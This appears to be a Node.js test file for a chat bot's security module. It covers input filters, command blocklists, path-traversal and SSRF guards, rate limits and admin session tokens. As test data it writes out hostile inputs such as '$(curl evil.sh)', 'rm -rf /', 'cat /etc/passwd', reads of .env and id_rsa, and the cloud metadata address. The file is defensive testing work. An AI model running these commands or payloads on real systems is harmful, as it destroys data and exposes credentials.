/**
 * Automated tests for core/security.js (Node built-in test runner, Node >= 18).
 * Run: node --test tests/
 */
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'fs';
import os from 'os';
import path from 'path';

// Isolate logger writes: point cwd at a temp dir BEFORE importing security.js
// (lib/logger.js resolves data/bot_activity.json relative to process.cwd()).
const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'ministeragent-security-test-'));
process.chdir(tmpDir);
process.env.SCRAPE_RESPECT_ROBOTS = 'false'; // avoid any network I/O in tests

const {
  isNsfwInput,
  containsDangerousPattern,
  isBlockedCommand,
  containsForbiddenCode,
  safeRepoPath,
  validateExternalUrl,
  checkRateLimit,
  getClientIp,
  createAdminSessionToken,
  verifyAdminSession,
  checkRobotsTxt,
  safeAxiosConfig,
} = await import('../core/security.js');

// ---------------------------------------------------------------- NSFW / input
test('isNsfwInput detects blocked terms', () => {
  assert.equal(isNsfwInput('download bokep terbaru'), true);
  assert.equal(isNsfwInput('NSFW content warning'), true);
  assert.equal(isNsfwInput('give me nudes'), true);
});

test('isNsfwInput allows normal text and non-string input', () => {
  assert.equal(isNsfwInput('hello world, how is the weather?'), false);
  assert.equal(isNsfwInput('assess the situation'), false); // word boundary
  assert.equal(isNsfwInput(null), false);
  assert.equal(isNsfwInput(12345), false);
  assert.equal(isNsfwInput(undefined), false);
});

test('containsDangerousPattern detects shell injection vectors', () => {
  assert.equal(containsDangerousPattern('$(curl evil.sh)'), true);
  assert.equal(containsDangerousPattern('test `whoami`'), true);
  assert.equal(containsDangerousPattern('cat /etc/passwd'), true);
  assert.equal(containsDangerousPattern('rm -rf /'), true);
  assert.equal(containsDangerousPattern('read .env file'), true);
});

test('containsDangerousPattern allows normal text', () => {
  assert.equal(containsDangerousPattern('hi bot, how are you?'), false);
  assert.equal(containsDangerousPattern(null), false);
});

test('isBlockedCommand matches blocked names case-insensitively', () => {
  assert.equal(isBlockedCommand('eval'), true);
  assert.equal(isBlockedCommand('EVAL'), true);
  assert.equal(isBlockedCommand('nekopoi'), true);
  assert.equal(isBlockedCommand('addplugin'), true);
  assert.equal(isBlockedCommand('menu'), false);
  assert.equal(isBlockedCommand(''), false);
  assert.equal(isBlockedCommand(null), false);
});

test('isBlockedCommand resists separator-injection bypasses', () => {
  // every variant below collapses to a blocked name after normalization
  assert.equal(isBlockedCommand('e.v.a.l'), true);
  assert.equal(isBlockedCommand('ev al'), true);
  assert.equal(isBlockedCommand('E-V-A-L'), true);
  assert.equal(isBlockedCommand('ev_аl'), true); // Cyrillic а
  assert.equal(isBlockedCommand('n e k o p o i'), true);
  assert.equal(isBlockedCommand('add_plugin'), true);
  // digit-bearing entries keep matching ('gpt4' normalizes like its input)
  assert.equal(isBlockedCommand('gpt4'), true);
  assert.equal(isBlockedCommand('g p t 4'), true);
});

test('isBlockedCommand stays exact after normalization (no false positives)', () => {
  // substring of a blocked name must NOT be blocked (e.g. 'ai' inside 'aimenu')
  assert.equal(isBlockedCommand('aimenu'), false);
  assert.equal(isBlockedCommand('shuffle'), false); // 'sh' inside
  assert.equal(isBlockedCommand('bash'), false);
  assert.equal(isBlockedCommand('everyday'), false); // 'eval' letters shuffled
  assert.equal(isBlockedCommand('evals'), false);
  assert.equal(isBlockedCommand('shopee'), false);
});

// ------------------------------------------------------ forbidden code scan
test('containsForbiddenCode detects dynamic code execution constructs', () => {
  assert.equal(containsForbiddenCode('const r = eval(userInput);'), 'eval()');
  assert.equal(containsForbiddenCode('new Function("return 1")()'), 'new Function()');
  assert.equal(containsForbiddenCode('const f = Function("return 1");'), 'Function() constructor');
  assert.equal(containsForbiddenCode('import vm from "vm";'), 'vm module');
  assert.equal(containsForbiddenCode('const vm = require("node:vm");'), 'vm module');
  assert.equal(containsForbiddenCode('await import("vm")'), 'vm module');
});

test('containsForbiddenCode allows normal plugin code', () => {
  assert.equal(containsForbiddenCode('export default { command: ["menu"], async run() {} }'), null);
  assert.equal(containsForbiddenCode('const evaluation = score + 1; // evaluate results'), null);
  assert.equal(containsForbiddenCode('handlerContext.evaluated = true;'), null); // word boundary
  assert.equal(containsForbiddenCode('import axios from "axios";'), null);
  assert.equal(containsForbiddenCode(''), null);
  assert.equal(containsForbiddenCode(null), null);
});

// ------------------------------------------------------------- safeRepoPath
test('safeRepoPath resolves legitimate relative paths', () => {
  const base = '/tmp/ministeragent-base';
  const resolved = safeRepoPath(base, 'media/sticker.webp');
  assert.equal(resolved, path.resolve(base, 'media/sticker.webp'));
  // base itself is allowed
  assert.equal(safeRepoPath(base, '.'), path.resolve(base));
});

test('safeRepoPath blocks path traversal', () => {
  assert.throws(() => safeRepoPath('/tmp/ministeragent-base', '../outside.txt'), /traversal/i);
  assert.throws(() => safeRepoPath('/tmp/ministeragent-base', 'a/../../etc/passwd'), /traversal/i);
});

test('safeRepoPath blocks absolute and null-byte paths', () => {
  assert.throws(() => safeRepoPath('/tmp/ministeragent-base', '/etc/passwd'), /Absolute or null-byte/i);
  assert.throws(() => safeRepoPath('/tmp/ministeragent-base', 'file\0.txt'), /Absolute or null-byte/i);
  assert.throws(() => safeRepoPath('/tmp/ministeragent-base', ''), /Invalid path/);
  assert.throws(() => safeRepoPath('/tmp/ministeragent-base', null), /Invalid path/);
});

test('safeRepoPath blocks sensitive file segments', () => {
  for (const p of ['.env', 'data/.env', 'creds.json', 'config/.git/config', 'keys/id_rsa', 'hosts.yml']) {
    assert.throws(() => safeRepoPath('/tmp/ministeragent-base', p), /sensitive file/i, `should block: ${p}`);
  }
});

// -------------------------------------------------------- validateExternalUrl
test('validateExternalUrl allows public http(s) URLs', () => {
  const ok = validateExternalUrl('https://example.com/page?q=1');
  assert.equal(ok.valid, true);
  assert.equal(ok.url, 'https://example.com/page?q=1');
  assert.equal(validateExternalUrl('http://8.8.8.8/').valid, true);
});

test('validateExternalUrl rejects missing/invalid/non-http URLs', () => {
  assert.equal(validateExternalUrl('').valid, false);
  assert.equal(validateExternalUrl(null).valid, false);
  assert.equal(validateExternalUrl('not a url').valid, false);
  assert.equal(validateExternalUrl('ftp://example.com/file').valid, false);
  assert.equal(validateExternalUrl('file:///etc/passwd').valid, false);
});

test('validateExternalUrl blocks local and internal hostnames', () => {
  for (const url of [
    'http://localhost/',
    'http://SHOP.local/',
    'http://db.internal/x',
    'http://api.localhost/y',
  ]) {
    assert.equal(validateExternalUrl(url).valid, false, `should block: ${url}`);
  }
});

test('validateExternalUrl blocks private/reserved IPv4 ranges', () => {
  for (const url of [
    'http://127.0.0.1/',
    'http://10.1.2.3/',
    'http://192.168.1.10/',
    'http://172.16.0.1/',
    'http://172.31.255.255/',
    'http://169.254.169.254/latest/meta-data/',
    'http://0.0.0.0/',
    'http://100.64.0.5/', // CGNAT range
  ]) {
    assert.equal(validateExternalUrl(url).valid, false, `should block: ${url}`);
  }
  // boundary checks: public ranges must stay allowed
  assert.equal(validateExternalUrl('http://172.32.0.1/').valid, true);
  assert.equal(validateExternalUrl('http://100.128.0.1/').valid, true);
  assert.equal(validateExternalUrl('http://8.8.8.8/').valid, true);
});

test('validateExternalUrl blocks IPv6 loopback, unique-local and link-local', () => {
  for (const url of [
    'http://[::1]/',
    'http://[fc00::1]/',
    'http://[fd12:3456:789a::1]/',
    'http://[fe80::1]/',
    'http://[febf::a]/',
    'http://[::]/',
  ]) {
    assert.equal(validateExternalUrl(url).valid, false, `should block: ${url}`);
  }
  assert.equal(validateExternalUrl('http://[2001:4860:4860::8888]/').valid, true); // public v6
});

test('validateExternalUrl blocks IPv4-mapped IPv6 targets', () => {
  for (const url of [
    'http://[::ffff:127.0.0.1]/',
    'http://[::ffff:10.0.0.5]/',
    'http://[::ffff:169.254.169.254]/',
  ]) {
    assert.equal(validateExternalUrl(url).valid, false, `should block: ${url}`);
  }
});

// ------------------------------------------------------------- checkRateLimit
test('checkRateLimit enforces per-user limit inside the window', async () => {
  const opts = { userId: 'user-a', maxRequests: 2, windowMs: 1000 };
  assert.equal((await checkRateLimit(opts)).allowed, true);
  assert.equal((await checkRateLimit(opts)).allowed, true);
  const third = await checkRateLimit(opts);
  assert.equal(third.allowed, false);
  assert.equal(third.dimension, 'user');
  assert.ok(third.retryAfterSec >= 1);
});

test('checkRateLimit enforces per-command limit before per-user limit', async () => {
  const opts = { userId: 'user-b', command: 'Sticker', maxRequests: 10, maxCmdRequests: 1, windowMs: 1000 };
  assert.equal((await checkRateLimit(opts)).allowed, true);
  const second = await checkRateLimit(opts);
  assert.equal(second.allowed, false);
  assert.equal(second.dimension, 'command');
});

test('checkRateLimit enforces per-IP limit with >=60s window', async () => {
  const opts = { ip: '203.0.113.9', maxIpRequests: 1, windowMs: 1000 };
  assert.equal((await checkRateLimit(opts)).allowed, true);
  const second = await checkRateLimit(opts);
  assert.equal(second.allowed, false);
  assert.equal(second.dimension, 'ip');
  assert.ok(second.retryAfterSec >= 1);
});

test('checkRateLimit allows again after the window expires', async () => {
  const opts = { userId: 'user-c', maxRequests: 1, windowMs: 50 };
  assert.equal((await checkRateLimit(opts)).allowed, true);
  assert.equal((await checkRateLimit(opts)).allowed, false);
  await new Promise((r) => setTimeout(r, 80));
  assert.equal((await checkRateLimit(opts)).allowed, true);
});

test('checkRateLimit accepts legacy string userId form', async () => {
  const res = await checkRateLimit('user-legacy', { maxRequests: 1, windowMs: 1000 });
  assert.equal(res.allowed, true);
  const second = await checkRateLimit('user-legacy', { maxRequests: 1, windowMs: 1000 });
  assert.equal(second.allowed, false);
  assert.equal(second.dimension, 'user');
});

// --------------------------------------------------------------- getClientIp
test('getClientIp ignores spoofable proxy headers by default', () => {
  const fakeReq = {
    headers: {
      get: (name) => ({ 'x-forwarded-for': '1.2.3.4, 5.6.7.8', 'x-real-ip': '9.9.9.9' }[name]),
    },
  };
  assert.equal(getClientIp(fakeReq), '127.0.0.1');
});

test('getClientIp uses proxy headers when TRUST_PROXY=true', () => {
  const fakeReq = {
    headers: {
      get: (name) => ({ 'x-forwarded-for': '1.2.3.4, 5.6.7.8', 'x-real-ip': '9.9.9.9' }[name]),
    },
  };
  process.env.TRUST_PROXY = 'true';
  try {
    assert.equal(getClientIp(fakeReq), '1.2.3.4');
  } finally {
    delete process.env.TRUST_PROXY;
  }
  assert.equal(getClientIp(fakeReq), '127.0.0.1'); // back to safe default
});

// --------------------------------------------------------- admin session HMAC
function fakeRequestWithCookie(value) {
  return { cookies: { get: (name) => (value === undefined ? undefined : { value }) } };
}

test('admin session token round-trips', () => {
  const token = createAdminSessionToken('admin@ministeragent.dev');
  assert.equal(verifyAdminSession(fakeRequestWithCookie(token)), true);
});

test('admin session rejects tampered, expired, malformed and missing cookies', async () => {
  const token = createAdminSessionToken('admin@ministeragent.dev');
  const [email, exp, sig] = token.split('|');
  const cryptoModule = await import('crypto');

  // tampered signature
  assert.equal(verifyAdminSession(fakeRequestWithCookie(`${email}|${exp}|${'0'.repeat(sig.length)}`)), false);
  // tampered email (signature no longer matches)
  assert.equal(verifyAdminSession(fakeRequestWithCookie(`evil@ministeragent.dev|${exp}|${sig}`)), false);
  // expired token (correctly signed, but timestamp in the past)
  const oldExp = Date.now() - 1000;
  const expired = `admin@ministeragent.dev|${oldExp}|${
    cryptoModule.createHmac('sha256', process.env.SESSION_SECRET || process.env.CSRF_SECRET || '')
      .update(`admin@ministeragent.dev|${oldExp}`).digest('hex')
  }`;
  assert.equal(verifyAdminSession(fakeRequestWithCookie(expired)), false);
  // malformed: wrong number of parts
  assert.equal(verifyAdminSession(fakeRequestWithCookie('just-one-part')), false);
  assert.equal(verifyAdminSession(fakeRequestWithCookie('a|b|c|d')), false);
  // missing / undefined cookie
  assert.equal(verifyAdminSession(fakeRequestWithCookie(undefined)), false);
  assert.equal(verifyAdminSession({}), false);
  assert.equal(verifyAdminSession(undefined), false);
});

// ------------------------------------------------------- robots / axios config
test('checkRobotsTxt short-circuits when SCRAPE_RESPECT_ROBOTS=false', async () => {
  assert.equal(await checkRobotsTxt('https://example.com/page'), true);
});

test('checkRobotsTxt rejects invalid URLs even with robots disabled off', async () => {
  delete process.env.SCRAPE_RESPECT_ROBOTS;
  try {
    assert.equal(await checkRobotsTxt('http://127.0.0.1/x'), false);
    assert.equal(await checkRobotsTxt('not a url'), false);
  } finally {
    process.env.SCRAPE_RESPECT_ROBOTS = 'false';
  }
});

test('safeAxiosConfig applies timeout and size caps', () => {
  const cfg = safeAxiosConfig('https://example.com/file.zip');
  assert.equal(cfg.timeout, Number(process.env.SCRAPE_TIMEOUT_MS || 10000));
  assert.ok(cfg.maxContentLength > 0);
  assert.equal(cfg.maxRedirects, 3);
});

test('safeAxiosConfig throws for blocked URLs', () => {
  assert.throws(() => safeAxiosConfig('http://169.254.169.254/'), /private IP ranges/i);
  assert.throws(() => safeAxiosConfig('not a url'), /Invalid URL format/);
});
